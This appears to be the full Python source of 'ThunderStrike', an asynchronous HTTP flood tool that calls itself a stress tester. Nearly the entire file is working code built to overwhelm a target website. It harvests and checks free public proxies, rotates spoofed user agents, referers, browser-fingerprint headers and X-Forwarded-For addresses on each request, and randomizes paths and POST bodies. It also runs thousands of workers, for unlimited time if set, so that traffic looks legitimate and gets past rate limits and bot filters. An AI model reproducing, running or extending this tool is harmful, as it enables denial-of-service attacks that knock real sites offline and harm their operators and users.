#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
 ═══════════════════════════════════════════════════════════════
  T H U N D E R S T R I K E  v3.1  —  Async Layer-7 Stress Tool
 ═══════════════════════════════════════════════════════════════
  v3.1: proxy pre-validation, split direct/proxy worker classes,
        keep-alive shared connector, 2-strike quarantine,
        round-robin rotation, self-maintaining pool.
  • Auto-scrapes + validates free HTTP proxies against the target
  • Rotates IP / User-Agent / Referer / headers EVERY request
  • Browser-grade fingerprint headers (sec-ch-ua, Sec-Fetch-*)
  • GET/HEAD/POST/PUT flooding with randomized paths & payloads
  • Single file. Single command. Authorized targets only.
 ═══════════════════════════════════════════════════════════════
 USAGE:
   python3 thunderstrike.py https://target.example -t 800 -d 300
   python3 thunderstrike.py https://target.example --no-proxy -t 800
   python3 thunderstrike.py https://target.example -m post -t 1200 -d 600
"""

import asyncio
import argparse
import random
import re
import ssl
import string
import subprocess
import sys
import time
from collections import deque

# ─── auto-install aiohttp ──────────────────────────────────────
try:
    import aiohttp
except ImportError:
    print("[*] installing aiohttp ...")
    subprocess.check_call([sys.executable, "-m", "pip", "install", "--quiet", "aiohttp"])
    import aiohttp

BANNER = r"""
╔══════════════════════════════════════════════════════════╗
║   ████████╗██╗  ██╗██╗   ██╗███╗   ██╗██████╗ ███████╗   ║
║   ╚══██╔══╝██║  ██║██║   ██║████╗  ██║██╔══██╗██╔════╝   ║
║      ██║   ███████║██║   ██║██╔██╗ ██║██║  ██║███████╗   ║
║      ██║   ██╔══██║██║   ██║██║╚██╗██║██║  ██║╚════██║   ║
║      ██║   ██║  ██║╚██████╔╝██║ ╚████║██████╔╝███████║   ║
║      ╚═╝   ╚═╝  ╚═╝ ╚═════╝ ╚═╝  ╚═══╝╚═════╝ ╚══════╝   ║
║     LAYER-7 STRESS TEST · ASYNC · Made in Pakistan       ║
╚══════════════════════════════════════════════════════════╝
"""

# ─── PROXY SOURCES ─────────────────────────────────────────────
PROXY_SOURCES = [
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=6000&country=all&ssl=all&anonymity=all",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://www.proxy-list.download/api/v1/get?type=http",
    "https://raw.githubusercontent.com/mmpx12/proxy-list/master/http.txt",
    "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-http.txt",
    "https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt",
    "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
]
PROXY_RE = re.compile(r"(\d{1,3}(?:\.\d{1,3}){3}):(\d{2,5})")

# ─── FINGERPRINT POOLS ─────────────────────────────────────────
DESKTOP_OS = [
    "Windows NT 10.0; Win64; x64",
    "Windows NT 10.0; WOW64",
    "Macintosh; Intel Mac OS X 10_15_7",
    "X11; Linux x86_64",
    "X11; Ubuntu; Linux x86_64",
]
MOBILE_OS = [
    "Linux; Android 13; SM-G991B",
    "Linux; Android 14; Pixel 8",
    "Linux; Android 12; moto g(60)",
    "iPhone; CPU iPhone OS 17_5 like Mac OS X",
    "iPad; CPU OS 17_4 like Mac OS X",
]
ACCEPT_SETS = [
    "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
    "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "*/*",
    "application/json,text/plain,*/*",
]
LANGS = [
    "en-US,en;q=0.9", "en-GB,en;q=0.8", "fr-FR,fr;q=0.9,en;q=0.7",
    "de-DE,de;q=0.9,en;q=0.7", "es-ES,es;q=0.9", "pt-BR,pt;q=0.9,en;q=0.8",
    "ru-RU,ru;q=0.9,en;q=0.7", "ja-JP,ja;q=0.9,en;q=0.6", "zh-CN,zh;q=0.9",
    "it-IT,it;q=0.9,en;q=0.8", "ko-KR,ko;q=0.9", "nl-NL,nl;q=0.9",
]
REF_BASES = [
    "https://www.google.com/", "https://www.bing.com/search?q=%KW%",
    "https://duckduckgo.com/?q=%KW%", "https://search.yahoo.com/search?p=%KW%",
    "https://www.facebook.com/", "https://twitter.com/", "https://t.co/",
    "https://www.reddit.com/", "https://www.linkedin.com/feed/",
    "https://www.instagram.com/", "https://www.pinterest.com/",
    "https://news.google.com/", "https://out.reddit.com/",
    "https://l.facebook.com/l.php?u=%TGT%", "https://www.youtube.com/",
]
KEYWORDS = ["news", "breaking", "best", "review", "guide", "free", "top+10",
            "how+to", "buy", "cheap", "2026", "tutorial", "download", "vpn"]

PATH_WORDS = ["index", "home", "about", "blog", "news", "contact", "wp-login",
              "shop", "products", "api", "v1", "v2", "user", "search", "page",
              "category", "article", "post", "admin", "login", "register",
              "dashboard", "account", "feed", "sitemap.xml", "robots.txt"]

POST_KEYS = ["username", "user", "email", "login", "q", "query", "keyword",
             "name", "search", "term", "id", "page", "action"]

_SSL = None


def ssl_ctx():
    global _SSL
    if _SSL is None:
        _SSL = ssl.create_default_context()
        _SSL.check_hostname = False
        _SSL.verify_mode = ssl.CERT_NONE
    return _SSL


def rnd_str(n=8):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def pick_ua():
    r = random.random()
    chrome_maj = random.randint(124, 141)
    firefox_maj = random.randint(125, 135)
    if r < 0.45:
        return f"Mozilla/5.0 ({random.choice(DESKTOP_OS)}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{chrome_maj}.0.0.0 Safari/537.36"
    if r < 0.60:
        return f"Mozilla/5.0 ({random.choice(DESKTOP_OS)}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{chrome_maj}.0.0.0 Safari/537.36 Edg/{chrome_maj}.0.{random.randint(2600,2900)}.44"
    if r < 0.72:
        return f"Mozilla/5.0 ({random.choice(DESKTOP_OS)}) Gecko/20100101 Firefox/{firefox_maj}.0"
    if r < 0.82:
        v = random.randint(16, 18)
        return f"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/{v}.4 Safari/605.1.15"
    if r < 0.92:
        return f"Mozilla/5.0 ({random.choice(MOBILE_OS[:3])}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{chrome_maj}.0.0.0 Mobile Safari/537.36"
    return f"Mozilla/5.0 ({random.choice(MOBILE_OS[3:])}) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1"


def build_headers(netloc, ua, is_post):
    chrome_family = "Firefox" not in ua and "Version/" not in ua.replace("AppleWebKit", "")
    chrome_maj = re.search(r"Chrome/(\d+)", ua)
    h = {
        "User-Agent": ua,
        "Accept": random.choice(ACCEPT_SETS),
        "Accept-Language": random.choice(LANGS),
        "Accept-Encoding": random.choice(["gzip, deflate, br", "gzip, deflate", "br;q=1.0, gzip;q=0.8"]),
        "Connection": "keep-alive",
        "Upgrade-Insecure-Requests": "1",
        "Cache-Control": random.choice(["max-age=0", "no-cache", ""]),
        "Pragma": random.choice(["no-cache", ""]),
    }
    ref = random.choice(REF_BASES)
    h["Referer"] = (ref.replace("%KW%", random.choice(KEYWORDS))
                       .replace("%TGT%", "https://" + netloc))
    if chrome_family and chrome_maj:
        maj = chrome_maj.group(1)
        h["sec-ch-ua"] = f'"Chromium";v="{maj}", "Google Chrome";v="{maj}", "Not-A.Brand";v="99"'
        h["sec-ch-ua-mobile"] = "?0" if "Mobile" not in ua else "?1"
        plat = "macOS" if "Macintosh" in ua else ("Windows" if "Windows" in ua else ("Android" if "Android" in ua else "Linux"))
        h["sec-ch-ua-platform"] = f'"{plat}"'
        h["Sec-Fetch-Dest"] = "document" if not is_post else "empty"
        h["Sec-Fetch-Mode"] = "navigate" if not is_post else "cors"
        h["Sec-Fetch-Site"] = random.choice(["same-origin", "cross-site", "none"])
        h["Sec-Fetch-User"] = "?1"
    if is_post:
        h["Origin"] = "https://" + netloc
        h["Content-Type"] = random.choice([
            "application/x-www-form-urlencoded",
            "application/json;charset=UTF-8",
            "multipart/form-data",
        ])
    if random.random() < 0.35:
        rip = ".".join(str(random.randint(1, 254)) for _ in range(4))
        h["X-Forwarded-For"] = rip
        h["X-Real-IP"] = rip
    return {k: v for k, v in h.items() if v}


def gen_body(content_type):
    if "json" in content_type:
        keys = random.sample(POST_KEYS, 3)
        return "{" + ",".join(f'"{k}":"{rnd_str(random.randint(4,14))}"' for k in keys) + "}"
    keys = random.sample(POST_KEYS, 4)
    return "&".join(f"{k}={rnd_str(random.randint(3,16))}" for k in keys)


def gen_path(base):
    style = random.random()
    path = base.rstrip("/")
    if style < 0.30:
        return path + "/" + random.choice(PATH_WORDS) + "/"
    if style < 0.50:
        sep = "&" if "?" in path else "?"
        return f"{path}{sep}_={int(time.time()*1000)}&sid={rnd_str(10)}"
    if style < 0.65:
        return f"{path}/{random.choice(PATH_WORDS)}/?p={random.randint(1,9999)}&ref={rnd_str(6)}"
    if style < 0.78:
        depth = random.randint(2, 4)
        return path + "/" + "/".join(rnd_str(random.randint(4, 9)) for _ in range(depth))
    return path + "/"


# ─── PROXY POOL ────────────────────────────────────────────────
class ProxyPool:
    """Validated, round-robin rotated, 2-strike quarantine."""

    def __init__(self, cap):
        self.cap = cap
        self.q = deque()
        self._seen = set()
        self.dead = set()

    def offer(self, addrs):
        added = 0
        for a in addrs:
            if a in self._seen or a in self.dead:
                continue
            if len(self.q) + added >= self.cap:
                break
            self._seen.add(a)
            self.q.append(a)
            added += 1
        return added

    def next(self):
        if not self.q:
            return None
        p = self.q.popleft()
        self.q.append(p)          # rotate to back
        return p

    def mark_dead(self, addr):
        self.dead.add(addr)
        try:
            self.q.remove(addr)
        except ValueError:
            pass

    def size(self):
        return len(self.q)


async def harvest(session):
    found = set()

    async def grab(url):
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=15)) as r:
                txt = await r.text()
                for m in PROXY_RE.finditer(txt):
                    found.add(m.group(1) + ":" + m.group(2))
        except Exception:
            pass

    await asyncio.gather(*(grab(u) for u in PROXY_SOURCES))
    lst = list(found)
    random.shuffle(lst)
    return lst


# ─── ENGINE ────────────────────────────────────────────────────
class Engine:
    def __init__(self, cfg):
        self.cfg = cfg
        self.pool = ProxyPool(cfg.max_proxies)
        self.stats = {"sent": 0, "ok": 0, "err": 0, "pxy_ok": 0, "pxy_err": 0}
        self.status_codes = {}
        self.stop = asyncio.Event()
        self.session = None
        self.jar = None
        self.validate_sem = asyncio.Semaphore(200)

    # ── request ──
    async def fire(self, proxy, timeout):
        c = self.cfg
        ua = pick_ua()
        is_post = c.method.upper() == "POST"
        headers = build_headers(c.netloc, ua, is_post)
        headers.update({k.strip(): v.strip() for k, v in c.extra_headers})
        if c.cookie:
            headers["Cookie"] = c.cookie
        path = gen_path(c.path)
        url = c.url if path == "/" else f"{c.scheme}://{c.netloc}{path}"
        kw = {
            "headers": headers,
            "proxy": ("http://" + proxy) if proxy else None,
            "allow_redirects": True,
            "timeout": aiohttp.ClientTimeout(total=timeout, connect=timeout),
        }
        if is_post:
            ct = headers.get("Content-Type", "application/x-www-form-urlencoded")
            kw["data"] = c.data if c.data else gen_body(ct)
        elif c.data and c.method.upper() == "PUT":
            kw["data"] = c.data
        async with getattr(self.session, c.method.lower())(url, **kw) as resp:
            code = resp.status
            self.status_codes[code] = self.status_codes.get(code, 0) + 1
            if code < 400:
                await resp.read()
            else:
                resp.release()
            return code

    # ── workers ──
    async def direct_worker(self, wid):
        c = self.cfg
        while not self.stop.is_set():
            try:
                self.stats["sent"] += 1
                await self.fire(None, c.direct_timeout)
                self.stats["ok"] += 1
            except Exception:
                self.stats["err"] += 1
            if c.delay > 0:
                await asyncio.sleep(c.delay)

    async def proxy_worker(self, wid):
        c = self.cfg
        while not self.stop.is_set():
            p = self.pool.next()
            if p is None:
                # pool dry — degrade to direct hit, keep the pressure on
                try:
                    self.stats["sent"] += 1
                    await self.fire(None, c.direct_timeout)
                    self.stats["ok"] += 1
                except Exception:
                    self.stats["err"] += 1
                continue
            try:
                self.stats["sent"] += 1
                code = await self.fire(p, c.proxy_timeout)
                self.stats["ok"] += 1
                self.stats["pxy_ok"] += 1
                if c.debug and random.random() < 0.01:
                    print(f"  [pw{wid}] HTTP {code} via {p}")
            except Exception:
                self.stats["err"] += 1
                self.stats["pxy_err"] += 1
                self.pool.mark_dead(p)
            if c.delay > 0:
                await asyncio.sleep(c.delay)

    # ── pool maintenance ──
    async def validate_one(self, p):
        async with self.validate_sem:
            try:
                async with self.session.get(
                    self.cfg.url,
                    proxy="http://" + p,
                    ssl=ssl_ctx(),
                    allow_redirects=False,
                    timeout=aiohttp.ClientTimeout(total=self.cfg.validate_timeout),
                ) as r:
                    r.release()
                    return p
            except Exception:
                return None

    async def rebuild_pool(self, first=False):
        raw = await harvest(self.session)
        if not raw:
            return 0
        if first:
            print(f"[*] harvested {len(raw):,} candidates — validating ...")
        results = await asyncio.gather(
            *(self.validate_one(p) for p in raw[:self.cfg.validate_max]))
        alive = [p for p in results if p]
        n = self.pool.offer(alive)
        if not first:
            print(f"[~] pool refresh: +{n} alive (pool={self.pool.size()})")
        return n

    async def maintainer(self):
        if self.cfg.no_proxy:
            return
        while not self.stop.is_set():
            await asyncio.sleep(max(self.cfg.refresh, 20))
            if self.stop.is_set():
                break
            try:
                await self.rebuild_pool()
            except Exception:
                pass

    async def reporter(self):
        start = time.time()
        prev = 0
        while not self.stop.is_set():
            await asyncio.sleep(3)
            el = time.time() - start
            rps = (self.stats["sent"] - prev) / 3.0
            prev = self.stats["sent"]
            codes = " ".join(f"{k}:{v}" for k, v in sorted(self.status_codes.items()))
            print(f"[{el:7.0f}s] sent={self.stats['sent']:,} ok={self.stats['ok']:,} "
                  f"err={self.stats['err']:,} rps≈{rps:.0f} alive={self.pool.size()} "
                  f"pxy_ok={self.stats['pxy_ok']:,} | {codes}")

    # ── run ──
    async def run(self):
        c = self.cfg
        self.jar = aiohttp.CookieJar(unsafe=True)
        conn = aiohttp.TCPConnector(
            limit=0, limit_per_host=0,
            ttl_dns_cache=300, enable_cleanup_closed=True, ssl=ssl_ctx(),
        )
        self.session = aiohttp.ClientSession(
            connector=conn, cookie_jar=self.jar,
            timeout=aiohttp.ClientTimeout(total=c.proxy_timeout),
            auto_decompress=False,
        )

        n_direct = c.workers if c.no_proxy else int(c.workers * c.direct_ratio)
        n_proxy = 0 if c.no_proxy else c.workers - n_direct

        try:
            if not c.no_proxy:
                await self.rebuild_pool(first=True)
                print(f"[+] {self.pool.size()} live proxies ready "
                      f"(cap {c.max_proxies})")
                if self.pool.size() < 20:
                    print("[!] weak validation yield — bump --direct-ratio")

            print(f"[*] workers: {n_direct} direct + {n_proxy} proxied")

            tasks = [asyncio.create_task(self.direct_worker(i)) for i in range(n_direct)]
            tasks += [asyncio.create_task(self.proxy_worker(i)) for i in range(n_proxy)]
            tasks.append(asyncio.create_task(self.maintainer()))
            tasks.append(asyncio.create_task(self.reporter()))

            if c.duration > 0:
                await asyncio.sleep(c.duration)
                print("\n[*] duration reached")
            else:
                while not self.stop.is_set():
                    await asyncio.sleep(1)
        except (KeyboardInterrupt, asyncio.CancelledError):
            print("\n[*] interrupt")
        finally:
            self.stop.set()
            await asyncio.sleep(0.4)
            for t in tasks:
                t.cancel()
            await asyncio.gather(*tasks, return_exceptions=True)
            await self.session.close()
            await asyncio.sleep(0.25)

        print("\n" + "═" * 62)
        print(f"  SENT {self.stats['sent']:,}  OK {self.stats['ok']:,}  ERR {self.stats['err']:,}")
        print(f"  proxy hits ok={self.stats['pxy_ok']:,} dead={self.stats['pxy_err']:,} "
              f"| pool left={self.pool.size()}")
        print(f"  STATUS: " + " ".join(f"{k}:{v}" for k, v in sorted(self.status_codes.items())))
        print("═" * 62)


# ─── CLI ───────────────────────────────────────────────────────
def parse_args():
    p = argparse.ArgumentParser(
        prog="thunderstrike",
        description="ThunderStrike v3.1 — async L7 stress test, validated rotating proxies.")
    p.add_argument("url", help="target URL, e.g. https://example.com/")
    p.add_argument("-t", "--workers", type=int, default=500,
                   help="total concurrent workers (default 500)")
    p.add_argument("-d", "--duration", type=int, default=60,
                   help="seconds to run, 0 = infinite (default 60)")
    p.add_argument("-m", "--method", default="GET",
                   choices=["GET", "HEAD", "POST", "PUT"],
                   help="HTTP verb (default GET)")
    p.add_argument("--path", default="/", help="base path (default /)")
    p.add_argument("--data", default="", help="static request body for POST/PUT")
    p.add_argument("--cookie", default="", help='extra Cookie header, e.g. "cf_clearance=x"')
    p.add_argument("-H", "--header", action="append", default=[],
                   metavar='"K: V"', help="extra static header (repeatable)")
    p.add_argument("--no-proxy", action="store_true", help="direct-only mode")
    p.add_argument("--direct-ratio", type=float, default=0.7,
                   help="fraction of workers that go direct (default 0.7)")
    p.add_argument("--direct-timeout", type=float, default=10,
                   help="timeout for direct requests (default 10s)")
    p.add_argument("--proxy-timeout", type=float, default=5,
                   help="timeout for proxied requests (default 5s)")
    p.add_argument("--validate-timeout", type=float, default=4,
                   help="proxy validation timeout (default 4s)")
    p.add_argument("--validate-max", type=int, default=6000,
                   help="max candidates tested per harvest round (default 6000)")
    p.add_argument("--max-proxies", type=int, default=400,
                   help="max live proxies kept in pool (default 400)")
    p.add_argument("--refresh", type=int, default=60,
                   help="seconds between pool refreshes (default 60)")
    p.add_argument("--delay", type=float, default=0.0,
                   help="sleep between a worker's requests (default 0)")
    p.add_argument("--debug", action="store_true", help="sampled verbose logging")
    a = p.parse_args()

    if not a.url.startswith(("http://", "https://")):
        a.url = "https://" + a.url
    from urllib.parse import urlparse
    u = urlparse(a.url)
    a.scheme, a.netloc = u.scheme, u.netloc
    a.path = u.path or "/"
    a.url = f"{a.scheme}://{a.netloc}{a.path}"

    a.extra_headers = []
    for h in a.header:
        if ":" in h:
            k, v = h.split(":", 1)
            a.extra_headers.append((k, v))
    return a


def main():
    print(BANNER)
    cfg = parse_args()
    print(f"[*] target : {cfg.url}")
    print(f"[*] method : {cfg.method}  workers={cfg.workers}  "
          f"duration={'∞' if cfg.duration == 0 else str(cfg.duration)+'s'}")
    if cfg.duration == 0:
        cfg.duration = 10 ** 9
    eng = Engine(cfg)
    try:
        asyncio.run(eng.run())
    except KeyboardInterrupt:
        pass


if __name__ == "__main__":
    main()
